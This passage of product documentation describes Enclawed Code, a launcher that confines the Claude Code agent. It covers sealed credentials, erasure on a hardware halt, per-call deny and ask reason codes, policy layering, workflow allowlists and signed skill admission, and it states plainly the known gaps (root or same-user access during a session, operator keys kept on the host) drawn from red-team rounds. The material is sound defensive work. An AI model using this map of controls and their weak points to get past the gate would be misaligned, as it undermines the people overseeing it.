| | Without an Enclaweder | With an Enclaweder |
|---|---|---|
| Claude subscription login (Free, Pro, Max, Ultra, Team, Enterprise) | The login plain `claude` uses; sign in with `/login`. | Each session's Claude Code keeps its login in Enclawed Code's login directory, `<state>/claude-code/claude-login` (claude runs with `CLAUDE_SECURESTORAGE_CONFIG_DIR` pointed at it; on macOS Claude Code keys its login Keychain item to that directory). Sign in once with Claude Code's own `/login` inside an `ecwcode` session; Claude Code writes and reads the credential itself, and Enclawed Code never opens a file there (the agent cannot read it either). It is kept between sessions and erased on a [hardware halt](#hardware-halt-and-claude-codes-login). |
| Anthropic API key | As Claude Code documents (`ANTHROPIC_API_KEY`, `apiKeyHelper`); passed through unchanged. | `ecwctl login api-key` seals it under the device (Linux). At launch it is opened into the launcher's memory only, and claude reaches Claude through the kit's auth relay on a unix socket in a private directory of the session, holding a fixed placeholder; the relay adds the key as `x-api-key` and sends the request over verified TLS to `api.anthropic.com` (only `POST /v1/messages` and `/v1/messages/count_tokens`). The key is in no file and no variable of the session, is dropped when the session ends, and is erased on a hardware halt. |
| Amazon Bedrock, Google Cloud's Agent Platform, Microsoft Foundry | As Claude Code documents; passed through unchanged. | The same (with an API key sealed, the relay serves the session and these variables are removed from claude's environment). |

**What counts as an API key.** Only a string in Anthropic's API key format, `sk-ant-api` followed by two digits, `-` and the key (`credentialKind` in `src/claude-login.mjs`). Anything else, including Claude OAuth access and refresh tokens, is treated as a subscription login: `login api-key` refuses it before any device step and writes nothing, and at launch a sealed store that does not hold an API key (a login placed there, sealed or not) refuses the launch and is never relayed.

**Logins an earlier build stored.** Earlier builds sealed a Claude login of their own (`<state>/claude-code/credentials/claude-login.sealed.json`, from `ecwctl login new`) or held copies of a login (`credentials/pending/`). Those stores are erased without being opened at the next launch with an Enclaweder and by `ecwctl login status` (`claude-code.login.legacy-erased`); sign in again with `/login` inside a session. `ecwctl login new`, `seal`, `resolve` and `watch` are retired (exit 1, saying what to use instead).

Limits, plainly: between sessions a subscription login is a file (or a Keychain item) Claude Code keeps, readable by programs running as you; an API key is sealed under the device. During a session the relay's socket lets a process of the same user have requests sent with the key (it cannot learn it), and the key is in the launcher's memory, which root, and a same-user process where `kernel.yama.ptrace_scope` is 0, can read: with a device bound the launch is refused unless that is 1 or more (`memory-not-shielded`).

### Hardware halt and Claude Code's login

When the held root halts during a session (the device is unplugged, fails a liveness check or reports tampering), every tool call is already denied; the launcher then:

1. stops **every process of the session first** and verifies that none is left (red-team N7b): claude is frozen (it stays alive as the child subreaper, so orphans keep being re-parented to it), its whole subtree, the scope's cgroup members, the processes carrying the session marker (environment or cgroup) and the launcher's own children started after claude are frozen and killed until none is left; then claude gets SIGTERM (3 s, so an interactive Claude Code restores the terminal) and SIGKILL, and everything is checked again. Only then is anything erased. If a process survived, the message lists it and `hardware.halt.credentials-erased` records `contained.verified: false` with the pids;
2. seals the session's context and the session's tool logins ([below](#the-sessions-context-and-tool-logins-sealed-ecwctl-context));
3. unless the policy sets `enclawedCode.onHardwareHalt.eraseClaudeCredentials: false`, erases **the session's own Claude Code login storage**: every file in Enclawed Code's login directory is overwritten once with random bytes through a write-only open and removed, then the directory (on macOS, the login Keychain item Claude Code keys to that directory is deleted too). Enclawed Code never reads the credential, before or during the erase (`test/hardware.test.mjs` records every read of that directory by the launcher across a halted session and requires none). It also erases **the API key sealed under the device**. Your own Claude Code login is not touched ("your own Claude Code login (outside Enclawed Code) was not touched" in the message);
4. records `hardware.halt.credentials-erased` (what was erased, what remains, never a secret), prints what happened and exits 4.

The latch stays DIRTY, so coming back needs the genuine device and a person at its console (`ecwctl recover-root`), [activation auth](#activation-auth), and, when the erase was on, a fresh `/login` inside an `ecwcode` session (or `ecwctl login api-key` again).

Limits, plainly: an overwrite is not guaranteed to reach the old blocks on SSDs, copy-on-write and journaling filesystems; erasing a local copy does not revoke a credential at Anthropic (sign out of the session at claude.ai, or revoke the API key in the Claude Console); an `ANTHROPIC_API_KEY` in the environment or an `apiKeyHelper` is not touched.

### The session's context and tool logins, sealed (`ecwctl context`)

```
ecwctl context status    the sealed stores, and any plaintext context left in Claude Code's own directory
ecwctl context discard   erase both sealed stores (recorded); the next launch starts with no context
```

Root on a compromised computer can run plain `claude` (or `claude -c`, `--resume`, `gh`, `git`, `npm`, `aws` ...) and carry on the person's work, using the person's context and the logins the person's sessions made. With an Enclaweder bound (command set 0.5), the context and the tool logins are not on the computer in a usable form between sessions (src/session-state.mjs over the kit's context-seal.ts and tool-credentials.ts). The model credential is a separate matter: an API key is sealed under the device, while a Claude subscription login stays where Claude Code keeps it ([logins and API keys](#claude-logins-and-api-keys-ecwctl-login)):

- **context.** Every session runs claude with `CLAUDE_CONFIG_DIR` pointed at a directory private to the session, under the session root, which is `XDG_RUNTIME_DIR` (memory-backed) first. Claude Code's context there is opened at launch from a store sealed to the launch's context box. That context is its transcripts and per-project memory (`projects/`), `todos/`, `plans/`, `file-history/`, `history.jsonl`, `tasks/`, `teams/`, `paste-cache/`, `image-cache/`, `backups/` and `debug/`. The context box is derived with KEY_DERIVE on the launch's device-verified activation and has its own purpose. At the end of the session, and at a halt, the context is sealed again and the directory erased. The configuration Enclawed Code admitted (`settings.json`, `CLAUDE.md`, `skills/`, `plugins/`, `agents/`, `commands/` and so on) is linked from the person's own directory. `.claude.json` is a copy and is discarded. Shell snapshots, session-env scripts and caches never outlive the session;
- **tool logins.** The session's tools are pointed at a second private directory through their own variables (`GH_CONFIG_DIR`, `NPM_CONFIG_USERCONFIG`, `AWS_*_FILE`, `CLOUDSDK_CONFIG`, `AZURE_CONFIG_DIR`, `DOCKER_CONFIG`, `KUBECONFIG`, `HF_TOKEN_PATH`, `TF_CLI_CONFIG_FILE`, `VAULT_CONFIG_PATH`). Git gets a global config of the session's own, which includes the person's and keeps credentials only in the session's store. The keyring's bus is removed from claude's environment. The person's own configuration is copied in and is never sealed or changed. At the end, what the session made is sealed to the tools box. A credential a tool wrote into the person's home anyway is sealed and erased. A credential file the session changed is restored. A key added to the ssh agent is removed;
- **binding.** Every seal records the store's digest in the audit log (`claude-code.context.sealed`, `.discarded`, `.refused`). A launch opens a store only when it is exactly what the log last recorded. Otherwise the launch is refused (`context-not-as-recorded`), and `context discard` starts afresh.

After the start, the launcher forgets every key that opens these stores: it can seal and open nothing. Plaintext context made outside Enclawed Code (with plain `claude`) stays where it is, and each launch notes it.

Limits, plainly: during a live session, root can read the two directories, the session's Claude Code login, and the launcher's memory, which holds a sealed API key while the session uses one. A credential written into the person's credential locations from outside the session while it runs is taken as the session's. The full closure is provider-side, with sender-constrained tokens bound to a device key: enclawed-oss `docs/security/session-takeover-root.md`.

### `ecwctl recover-root`

Clears a DIRTY latch with the genuine bound device present, with the open core's own checks: it lists the latch files (read only), refuses without an interactive terminal, requires activation auth, asks you to type the serial printed on the device, then calls the framework's recovery, which compares the present device's key with the bound one and runs a fresh challenge-response before it clears anything. Every attempt is recorded (`claude-code.hardware.recover`). Exit 0 when recovered or nothing is DIRTY, 1 otherwise.

`ecwctl doctor` shows the current status (`hardware root: software-only`, or the device's status). Every `session.start` record includes the hardware status and mode.

### `ecwctl recover-anchor`

Frees a BUSY anchor channel (red-team round 4, N15). The Enclaweder has one anchor session; whoever opens it first holds it, so a process that opened it and kept it, or a logger that crashed without closing it, makes every later launch stop with `ALARM ANCHOR_SESSION_BUSY`. The alarm says how to recover:

- **Firmware 0.2 or later** (session lease): the device ends a session 120 s after its holder's last renewal. The launcher's anchor sink renews it every 30 s while the session runs (`ANCHOR_KEEPALIVE`) and reopens as the next session after a lapse, so a crashed holder clears by itself; the alarm prints the time left (`waitMs`). To recover at once, `ecwctl recover-anchor --operator-offline N` takes the channel over with an operator quorum of N (PROTOCOL.md, "Operator takeover"): for each operator it prints the exact message the device checks; the operator signs it with their Ed25519 key on their own device (a hardware token or an offline station) and pastes the 64-byte signature (hex). The new session is closed at once. A takeover counts on the device as an open by another session, so the next launch is refused (exit 6) until you run [`ecwctl audit accept`](#ecwctl-audit-accept). Recorded as `claude-code.hardware.anchor-takeover`.
- **Operator keys must stay off this host** (round 5, R5-L): keep them in the device quorum's own hardware or offline (removable media plugged in for this command only). The command's host-side gates (an interactive terminal, activation auth, the word `TAKEOVER` typed in) are a convenience, not a control: any process of your user can call the framework's takeover directly with the keys, so the only real gate is the device's operator-signature quorum, and it is only as strong as where the keys are kept. So Enclawed Code accepts only signatures made elsewhere: `--operator-key FILE` is refused by `recover-anchor` and `recover-root` (a key file here is on this host), and the operator path (`--operator-offline`) of both commands is refused while an operator private key is found on this host: an Ed25519 private key (PEM/PKCS#8 or DER) in a directory named for operators (`operator*`, `quorum*`, `custod*`) under `~/.enclawed`, the state directory, `~/.config/enclawed`, `~/.config/ecwcode` or `~/.ecwcode`, a key file named like one (`*operator*`, `*quorum*`, `*custod*`) directly in your home, those directories or the current directory, or any key file a policy document names. The refusal lists what it found; move those keys off the machine and run the command again. SSH keys, other tools' signing keys and provisioning tools outside Enclawed Code are not looked at and keep working; the check runs only in Enclawed Code's own operator commands, before anything touches the device, and is recorded (`code: operator-key-on-host`). recover-root's two-factor path (authenticator code and recovery code, verified by the device) does not use operator keys and is not affected.
- **New recovery codes:** `ecwctl recovery-codes reissue [--codes N] [--signatures FILE] [--operator-key FILE]...` replaces the Enclaweder's one-time recovery codes (each two-factor recovery spends one) with a fresh set, authorized by the device's operator quorum: the framework's reissue (enclawed 2.0.9) prints the exact message, the operators sign it on their offline machine and paste the signatures (or give `--signatures FILE`, one hex signature per line), and the new codes are shown once on this terminal only (never written anywhere) and confirmed from your paper copy before the device takes them. Interactive terminal only. `--operator-key` follows the setting below like `recover-root`. Every attempt is recorded (`claude-code.hardware.recovery-reissue`).
- **Operator keys on this host, by policy** (enclawed 2.0.9): an owner who keeps operator keys on this machine (a provisioning station) can set `"hardwareRoot": { "operatorKeyOnHost": "allow" }` in the policy (`ecwctl policy operator-key-on-host allow|refuse`; a policy change, saved with your second factor and approved by the Enclaweder; `ecwctl policy show` says which is in effect). With `allow`, `recover-root` and `recover-anchor` accept `--operator-key FILE` (PKCS#8 PEM or DER, or a raw 32-byte seed; mode 600): the key signs the device's live challenge in the same command, and an operator key found on this host is a warning naming its path instead of a refusal; both are recorded (`outcome: operator-key-on-host-allowed`). `refuse` (the default, also when the setting is absent) keeps the rule above. An administrator's policy can keep `refuse` for everyone (a user file can only tighten it).
- **Firmware 0.1** (no lease): stop every Enclawed Code session on the machine, then unplug the Enclaweder and plug it back in (the device ends an anchor session only when it is re-enumerated), and start again.
- Without `--operator-offline`, `recover-anchor` prints this procedure.
- **No takeover by your own two factors yet.** With a hostile process of your user holding the channel (it keeps renewing the lease), the only ways back today are the operator quorum or a replug (the latch session then trips DIRTY: recover it with `recover-root`). A takeover authorized by your authenticator code and a recovery code, both verified on the device, needs a device command the current firmware does not have (round 5, N15). Software-only, a process outside the agent holding the channel is a compromised-host attack. If the channel is BUSY again right away, something on the machine is opening it: investigate (`ecwctl audit verify`).

The launcher always closes its session (`closeHeadAnchorSessions()`) before it releases the hardware root.

---

## Reason codes

Each `claude-code.tool.pre` record has a `codes` array. The reason shown to you contains the same information in words.

| Code | Decision | Meaning |
|---|---|---|
| `protected-path` | deny | The write (or a non-read-only command) targets Enclawed Code's own state, policy, audit log, history, code, Node binary, session files or hardware latch. |
| `secret-path` | deny | A read tool, or a shell command, that reaches one of [the secrets](#secrets-the-agent-may-not-read). |
| `hardlinked-path` | deny / irreversible | The write target has more than one hard link: denied when it is one of Enclawed Code's protected files, irreversible otherwise. |
| `owner-unauthenticated` | deny | The hardware relay did not prove the session secret. |
| `device-attestation-failed` | deny | The Enclaweder's answer was not a fresh, certified signature from the device bound at launch. |
| `egress-host-not-allowlisted` | ask | `WebFetch` to a host not on `allowedHosts`, with no list configured. |
| `symlinked-path` | ask | The write reaches another path through a symbolic link. |
| `git-config-runs-programs` | ask | The repository's git config can make this git read start a program. |
| `settings-env-overrides` | ask | A settings file sets a variable that changes what shell commands run. |
| `hardware-dirty` | deny | The Enclaweder reports DIRTY. |
| `hardware-unavailable` | deny | The Enclaweder is bound but unavailable. |
| `hardware-required-missing` | deny | `ENCLAWEDER_ROOT=required` and no device is bound. |
| `hardware-boot-refused` | deny | The per-call boot refused (a required device absent, a latched DIRTY, an accredited session that may not continue without its device). |
| `owner-unavailable` | deny | The Enclawed Code launcher holding the device for this session cannot be reached. |
| `hardware-halted` | deny | The device owner reported a halt. |
| `tool-not-allowlisted` | deny | Not on `allowedTools` while allowlists are enforced. |
| `host-not-allowlisted` | deny | `WebFetch` host not on `allowedHosts`. |
| `read`, `read-only-retrieval`, `session-internal`, `subagent`, `read-only-command` | allow | See the decision table. |
| `history:snapshot`, `history:git-clean`, `history:scratch` | allow | The write's history exists or is irrelevant. |
| `exec-config-path` | irreversible | Execution-config path. |
| `untracked-overwrite` with `git-untracked`, `git-ignored` or `git-state-unknown` | irreversible | Replaces the content of an existing file git does not track or ignores (snapshot kept). |
| `no-history-path`, `no-history-tool`, `over-size-cap`, `over-retention-budget`, `outside-allowed-roots`, `special-file`, `unreadable`, `store-failed`, `unresolvable-path`, `no-history` | irreversible | No history can be kept for the write. |
| `shell:<code>` | irreversible | `<code>` is one of `no-command`, `command-too-long`, `unbalanced-quote`, `shell-expansion`, `shell-metacharacter`, `env-assignment`, `command-not-allowlisted`, `argument-not-read-only`. |
| `mcp-tool` | irreversible | MCP tool. |
| `unknown-tool` | irreversible | Tool not known to be reversible. |
| `workflow:tool-not-allowed`, `workflow:path-not-allowed`, `workflow:command-not-allowed`, `workflow:mcp-tool-not-allowed`, `workflow:skill-not-allowed` | deny | Outside the session's [workflow profile](#workflow-profiles). Denied in every permission mode. |
| `skill-not-verified` | deny | The `Skill` tool named a skill that is not in the session's verified set. |
| `skill-script-not-verified` | deny | A shell command names, or runs in, a skill directory that is not in the verified set. |
| `mcp-server-not-admitted`, `mcp-tool-not-pinned` | deny | The MCP tool is not a pinned tool of a server admitted for the session. |
| `claude-ai-connector-not-allowed` | deny | A claude.ai connector tool (`mcp__claude_ai_*`) the policy does not list. |
| `pre-approved` | (added) | Irreversible, allowed by `preApprovedIrreversibleTools`. |
| `no-person:bypassPermissions` | (added) | Irreversible, denied because nobody can be asked. |

"Irreversible" means ask, unless one of the two added codes applies.

---

## Policy

### Where it is read from

1. The organization's managed policy, if the file exists. It is the **base**: a user policy file (2 to 5) is layered over it **tighten-only**. It must be owned by root, mode no wider than 0644, not a symlink, in root-owned directories no group or other user can write (the same check as the [opt-out file](#admin-only-opt-outs)); a managed file that fails the check, or is invalid, refuses the start (it is never skipped). Only this file may set the flavor (`"enclawedCode": { "flavor": "enclaved" }`, exactly `open` or `enclaved`):

   | OS | Path |
   |---|---|
   | Linux | `/etc/enclawed/claude-code/policy.json` |
   | macOS | `/Library/Application Support/Enclawed/claude-code/policy.json` |
   | Windows | `C:\ProgramData\Enclawed\claude-code\policy.json` |

2. `ENCLAWED_CONFIG_PATH` in the environment you start `ecwcode` from (your shell). The launcher resolves it once and records it in the session file. A settings file's `env` cannot change it: the hook never reads its environment, and the launcher pins the name if a settings file sets it.
3. The file named by `ecwctl policy use <path>` (kept in `<state>/claude-code/config.json`; `policy use --clear` removes it).
4. **Enclawed Code's own policy**, `<state>/claude-code/enclawed.json` (default `~/.enclawed/claude-code/enclawed.json`), written by `ecwctl policy init`. Keeping it separate means Enclawed Code's policy never changes the Enclawed gateway's config.
5. The Enclawed gateway's config, located the way the gateway does (without `ENCLAWED_CONFIG_PATH`, handled above): `~/.enclawed/enclawed.json` if it exists; else `~/.openclaw/openclaw.json`; else `enclawed.json` in the workspace directory. `~` is `ENCLAWED_HOME` when set, otherwise your home directory. Enclawed Code reads it and never writes it.

Of 2 to 5, the first file that exists is your policy (`ecwctl policy show` lists them all, marks it, and lists what was refused). In managed mode (no launcher) the hook uses 1, 3, 4 and 5 with the OS account's home directory. All have the shape `{ "enclawed": { "policy": { ... } } }`; Enclawed Code's own options live beside it in a top-level `enclawedCode` block (see [Enclawed Code options](#enclawed-code-options)).

**Flavor.** The managed policy's `enclawedCode.flavor` (open without a managed policy). `ENCLAWED_FLAVOR` in your shell can only raise it: `enclaved` turns an open base into enclaved, `open` never lowers an enclaved one, and any value that is not exactly `open` or `enclaved` (`permissive`, `Enclaved`, a typo) is read as `enclaved`, the strictest, with a warning.

**Layering.** With a managed policy, or in the enclaved flavor, your policy is applied **tighten-only** over the base (the managed policy, or the flavor's defaults): `enforceAllowlists: false` over a true base, an `allowedTools`/`allowedHosts`/`preApprovedIrreversibleTools`/`scratchPaths` entry the base does not have, `commandNetwork: "host"` over `none`, a larger `history.maxFileBytes`/`maxTotalBytes`, a **smaller** `history.maxAgeDays`, a higher clearance, a weaker `inputCleaner`, `eraseClaudeCredentials: false`, a longer `auth.unlockMinutes`, `skills.bundled: "on"`, a `claudeAiConnectors`/`overwritablePaths` entry the base lacks, a profile that replaces one of the base's or a project binding that changes one of the base's are each refused (the base value stays), printed and recorded in `claude-code.launch.opt-outs`. Everything that narrows the base applies. In the open flavor without a managed policy, your file is the policy, layered on the open defaults as before. `allowedTools`, `allowedHosts` and `preApprovedIrreversibleTools` are trimmed and lowercased when loaded, so `"Read"` and `"Docs.Example.com"` match.

| Situation | open flavor | enclaved flavor | managed policy |
|---|---|---|---|
| no file | open defaults (allowlists not enforced) | enclaved defaults: allowlists enforced, `allowedTools` empty, `allowedHosts` loopback only, so every tool is denied | (not applicable) |
| file has no `enclawed.policy` block | open defaults | allowlists enforced, all lists empty | the flavor's defaults, as in the first two columns |
| the gateway's config is not plain JSON, or its block is invalid | defaults, with a note (`doctor` shows it) | every `PreToolUse` denied | every `PreToolUse` denied |
| Enclawed Code's own file, a `policy use` file or `ENCLAWED_CONFIG_PATH`'s file is not valid JSON or invalid | every `PreToolUse` denied | every `PreToolUse` denied | every `PreToolUse` denied |
| file exists but cannot be read | every `PreToolUse` denied | every `PreToolUse` denied | every `PreToolUse` denied |

### Policy commands

```
ecwctl policy init [--tool T]... [--host H]... [--enforce] [--scratch DIR]... [--pre-approve T]...
                              [--max-file-bytes N] [--max-total-bytes N] [--max-age-days N]
                              [--erase-credentials-on-halt yes|no] [--auth-method M] [--file P] [--force] [--yes] [--json]
ecwctl policy show [--json] | path | edit [--file P] | validate [FILE]
ecwctl policy add-tool|remove-tool T... | add-host|remove-host H...
ecwctl policy use PATH | --clear
ecwctl policy rules [--json] | remove-rule ID
ecwctl policy history-dir FOLDER | --default
ecwctl policy agent-undo on|off
```

A file an `ecwctl` argument names (`--file P`, `policy use FILE`, `mcp import FILE`, `trust add ID PEM`, `--signatures`) is read only with you at a terminal: a command run by the agent, with no terminal, refuses before reading it.

`history-dir FOLDER` sets `enclawed.policy.history.dir`: where the kept versions are stored (any absolute folder, on this disk or another SSD or HDD). The folder is made once your second factor has approved the change, yours alone (mode 0700); `--default` goes back to `<state>/history`. It applies from the next session; versions already kept stay where they are. A launch whose folder is gone (its disk unplugged) does not start claude and says `the history folder ... is not there (is its disk connected?)`; it never makes the folder at a launch, since an unplugged disk's mount point is often an empty folder on the main disk. `ENCLAWED_HISTORY_DIR` given at launch still wins. Every kept version is stored encrypted (enclawed 2.0.23: ML-KEM-768 and X25519 into AES-256-GCM, per copy); the key is `<state>/history-key.json` (0600), never in the history folder.

`agent-undo on|off` sets `enclawed.policy.history.agentUndo` (off unless set). On, the agent's `ecwctl history restore ID` in a session restores, with no person, a version the audit log records an agent's write, edit or delete kept, to the file it was recorded for (no `--to`, no `--unverified`), and records `claude-code.history.agent-undo`; what it replaces is kept. Only when all hold: the entry is the file's newest, of one of the session's project folders; the file still holds exactly what the agent wrote (nothing outside the agent changed it) and is not as committed; the hook would allow writing that content there now; it does not make the file executable unless it is now; and no Claude Code settings the session loads (managed, user, each project folder's) has a Write/Edit/MultiEdit/NotebookEdit rule in `deny` or `ask`, or plan mode. Otherwise a person restores it (the refusal names a settings rule when that is why).

`rules` lists every approval a person remembered at Enclawed Code's prompt, active, removed and ignored ones (see [approve and remember](#3-approval-only-for-actions-with-lasting-consequences)); `remove-rule ID` stops one after the second factor, keeping it in the record marked removed.

`init` writes Enclawed Code's own policy (or `--file`). At a terminal and without `--yes` it asks: enforce a tool allowlist (offering Claude Code's tools with a default pick), hosts `WebFetch` may reach without asking, pre-approved irreversible tools, scratch directories, the credential erase on a hardware halt, the input cleaner (`on`, `audit` or `off`; flag `--input-cleaner`), and the activation auth method. With flags and `--yes` it asks nothing, for install scripts. It refuses to replace an existing file without `--force`. Every write is validated exactly as the hook loads it (the framework's loader after normalization; `"*"` is refused in every list), written atomically with mode 0600, and recorded as `claude-code.policy.change` with the SHA-256 of the file before and after. Every write needs the second factor, so enroll first (`ecwctl auth enroll`); before that, `policy init` saves nothing and says `enroll your second factor first: ecwctl auth enroll` (exit 1). Turning `eraseClaudeCredentials` off is recorded as disabling a protection. With an Enclaweder bound, a policy write asks for one authenticator code, which the device checks for the new effective policy: it is both the write's second factor and the device's approval. If the device does not approve it, the file is put back as it was and the previous approved policy stays in effect (`claude-code.policy.change-rolled-back`). Turning the credential erase off asks for its own factor first and then for the authenticator's next code (a code works once). Code prompts do not show what you type. A running session keeps deciding under the policy it was started with (its files are copied into the session at launch): a policy saved during a session applies from the next `ecwcode` session. With an enforced allowlist, a tool it does not list is asked about at Enclawed Code's prompt (where a person can be asked): the approval text allows it once, the text followed by ` add` also adds it to your allowed tools with the one-code save above; a tool an administrator's managed policy or the enclaved flavor does not allow is refused.

### Enclawed Code options

```json
{ "enclawedCode": {
    "onHardwareHalt": { "eraseClaudeCredentials": true },
    "auth": { "method": "auto", "required": true, "unlockMinutes": 10 },
    "inputCleaner": "on" } }
```

A policy file written by an earlier build names this block `codenclawed` (or `enclawde`); it is read the same way, and a file with more than one of these blocks is refused.

| Key | Default | Meaning |
|---|---|---|
| `onHardwareHalt.eraseClaudeCredentials` | `true` | Erase the session's Claude Code login storage (never read) and the API key sealed under the device when the hardware root halts mid-session. |
| `auth.method` | `auto` | `auto` or `fido2` (the only accepted factor; the retired methods are refused with the reason). |
| `auth.required` | `true` | Two-factor authentication is mandatory: only `true` is accepted. |
| `inputCleaner` | `on` | The [input cleaner](#the-input-cleaner): `on` removes hidden characters from tool results before the model reads them, `audit` only records what it would remove, `off` turns it off. Any other value is an error. |
| `auth.unlockMinutes` | `10` | How long an interactive verification unlocks headless runs in the same login session: a whole number of minutes from 1 to 480; a user file cannot raise the managed policy's value. |
| `flavor` | (open) | `open` or `enclaved`. **Managed policy only**: in any other file it is an error. |
| `overwritablePaths` | `[]` | Files and directories the agent may overwrite although git does not track or ignores them (generated files, build outputs, a `.env.local` you regenerate): absolute, or relative to the project; each entry covers the path and everything under it, compared exactly (no case folding, no wildcards). A snapshot is still kept. `""`, `.`, a filesystem root and `..` segments are errors. Without an entry, [overwriting such a file](#file-writes) asks. |

Unknown keys or wrong types are errors, as in the policy block.

### Keys Enclawed Code honors

| Key | Type | Default | Effect in Enclawed Code |
|---|---|---|---|
| `enforceAllowlists` | boolean | open: `false`; enclaved: `true`; when a file is present without the key: the flavor's value | Turns on the `allowedTools` check, and the `allowedHosts` check for `WebFetch`. |
| `allowedTools` | string array | `[]` | Tools allowed to run while allowlists are enforced. Compared exactly with the lowercased tool ids, so write them lowercase (`read`, `bash`, `mcp__github__create_issue`, or gateway ids such as `exec`). |
| `allowedHosts` | string array | open: `[]`; enclaved without a file: `127.0.0.1`, `::1`, `localhost` | Hosts `WebFetch` may reach. Enforced when allowlists are enforced or the list is non-empty. Compared with the URL's lowercased hostname, so write them lowercase. |
| `preApprovedIrreversibleTools` | string array | `[]` | Irreversible calls of these tools run without asking (still recorded; still denied by a hardware halt or the allowlist). Ids are trimmed and lowercased; empty ids and `*` are rejected. |
| `scratchPaths` | string array of absolute directories | `[]` | Writes inside them need no history. No wildcards; entries covering the filesystem root or a home directory are rejected. |
| `history.maxFileBytes` | whole number, 1 to 268435456 (256 MiB) | 16777216 (16 MiB) | Larger files get no snapshot (`over-size-cap`). Outside the range: the policy is invalid. |
| `history.maxTotalBytes` | whole number of bytes, 1 or more (no ceiling: 100 exabytes is used exactly as given) | 10737418240 (10 GiB) | What a snapshot past it does is `history.whenFull`. Not a whole positive number: the policy is invalid. |
| `history.whenFull` | `"extend"`, `"erase"` or `"ask"` | `"extend"` | `extend`: the history grows past `maxTotalBytes` while the filesystem it is on stays at or under 80% used, then a snapshot is refused (`over-retention-budget`). `erase`: the oldest history is erased until the snapshot fits (a user policy over an administrator's may not choose it). `ask`: one question when the history fills: the approval text lets writes go without a copy while it is full, with ` erase` or ` extend` the session does that from then on and the asked write keeps its copy. |
| `history.maxAgeDays` | whole number of days, 7 to 365 | 30 | Retention for `history prune`. A smaller age would prune the restore points that "reversible" writes rely on, so values below 7 (or not whole days) make the policy invalid, and a user file cannot lower the managed policy's value. |
| `history.noHistoryPaths` | string array of absolute paths or `*`/`**` globs | `[]` | Writes there keep no history, so they are irreversible. Root or whole-home entries are rejected; `?`, `[]`, `{}` are not allowed. |
| `history.noHistoryTools` | string array | `[]` | Writes by these tools keep no history (Claude Code names or gateway ids, lowercased). |

`allowedChannels`, `allowedProviders`, `commandNetwork`, `maxOutputClearance` and `defaultDataLabel` are validated (an invalid value makes the block invalid) but have no effect in Enclawed Code. Unknown keys in `history` are rejected; unknown top-level policy keys are ignored.

Example:

```json
{
  "enclawed": {
    "policy": {
      "enforceAllowlists": true,
      "allowedTools": ["read", "glob", "grep", "write", "edit", "bash", "agent", "todowrite"],
      "allowedHosts": ["docs.python.org"],
      "preApprovedIrreversibleTools": ["mcp__github__create_pull_request"],
      "scratchPaths": ["/srv/agent-scratch"],
      "history": { "noHistoryPaths": ["/data/datasets/**"], "maxFileBytes": 16777216, "maxAgeDays": 14 }
    }
  }
}
```

---

## Workflow profiles, skill admission and MCP admission

Three admission checks run before a session starts and again at the gate for every call. Each one only narrows what the base policy allows: a call that passes them still gets the ordinary decision (allowlists, protected paths, reversibility, pre-approval).

### Workflow profiles

A workflow profile is an allowlist for one kind of work. Anything outside it is **denied, not asked**, in every permission mode (`bypassPermissions` included), with a reason naming the profile. Its purpose is to make a hallucinated but technically permitted destructive action impossible: under `review`, `rm data/dummy_1.txt` is denied whatever the permission mode.

```
ecwcode --workflow review [claude options]
ecwctl policy workflow list            # built-in and policy profiles, and the project bindings
ecwctl policy workflow show review
ecwctl policy workflow bind docs [--project DIR]   # this project runs only under "docs" (two-factor)
ecwctl policy workflow unbind [--project DIR]
```

Built-in profiles (a policy profile with the same name replaces one):

| Profile | Tools | Writes | Shell commands | Network, MCP, skills |
|---|---|---|---|---|
| `review` | read, session, agent, shell | none | `@read-only` (the read-only allowlist) | none |
| `docs` | read, session, agent, write, shell | `docs/**` | `@read-only` | none |
| `build` | read, session, agent, write, shell | the project | `@read-only` and an allowlist of build and test commands (`npm test`, `make *`, `cargo build *`, `go test *`, `pytest *`, ...) | none |
| `ops` | read, session, shell | none | only what the policy lists (none built in) | none |

A profile in the policy (`enclawedCode.workflows.<name>`): `tools` (tool classes `read`, `web`, `write`, `shell`, `agent`, `session`, `skill`, `mcp`, or exact tool names), `paths.read` and `paths.write` (globs, project-relative or absolute; `**` crosses directories; reads default to the project), `commands` (`@read-only`, or one simple command per pattern; a trailing `*` takes any further arguments; a compound, redirected or expanded command never matches a pattern), `mcpTools` (`mcp__<server>__<tool>` or `mcp__<server>__*`) and `skills` (names, or `*` for any verified skill). Unknown keys are refused when the policy loads.

Selection: `--workflow NAME` at launch, or `enclawedCode.projectWorkflows` (`{ "<project dir>": "<profile>" }`, the nearest bound ancestor wins). A bound project refuses a different `--workflow`; an unknown name refuses the launch. The resolved profile goes into the session file, so the hook never re-reads it. Records: `claude-code.workflow.select` at every launch, `claude-code.workflow.change` when a project's profile (name or definition digest) differs from its previous launch, `claude-code.workflow.binding` for `bind`/`unbind`, and the `workflow` field of every `claude-code.tool.pre`. `policy show` and `doctor` print the profile bound to the current directory. In managed mode the project binding applies; `--workflow` needs per-session hooks and is refused there.

### Skill admission

Before a session starts, every skill Claude Code would load is verified against its signed formal bundle by the **biconditional criterion**: a skill is admissible only if its implementation does exactly what its declared specification states, in both directions.

- **Specification:** the capability set in the skill's `SKILL.md` frontmatter, `enclawed-capabilities: [fs.read, spawn.proc]` (from `net.egress`, `fs.read`, `fs.write.rev`, `fs.write.irrev`, `tool.invoke`, `spawn.proc`, `publish`, `pay`, `mutate.schema`; none declared means none).
- **Implementation:** every file of the skill directory. The effects its scripts can produce are computed by the framework's sound static effect analysis (Method A of enclawed-oss `enclawed/src/skill-formal-static.mjs`).
- **Both directions:** every effect the implementation can produce is declared (no undeclared effect; no reflective construct such as `eval`, `exec` or a dynamic import; no file the analysis cannot read, such as a binary), and every declared capability is produced by the implementation (no declared behavior it does not have).
- **The bundle** (`produceFormalBundle` of enclawed-oss `enclawed/src/skill-formal-bundle.mjs`: Method A/B/C evidence and an Ed25519-signed attestation) is a cache, not a trust source. At every launch Enclawed Code recomputes the skill's manifest from disk (a content digest of every file, `SKILL.md` included), checks the attestation's manifest hash and signature against the [trust list](#trust-model), re-runs Methods A, B and C (`verifyFormalBundle`) and the biconditional.

A skill is `verified`, or one of: `unverified` (no bundle), `tampered` (its files, or the bundle's manifest, changed after signing), `drifted` (the evidence no longer reproduces) or `failed` (unsigned, signer not trusted, the criterion does not hold, a symbolic link or unreadable file in it).

Where skills come from: the project's `.claude/skills/*/SKILL.md` and nested `.claude/skills` below it, `<config dir>/skills`, `--add-dir` directories, enabled plugins (`enabledPlugins` in the settings sources `--setting-sources` selects, and `--settings`; install paths from `<config dir>/plugins/installed_plugins.json`) and `--plugin-dir`.

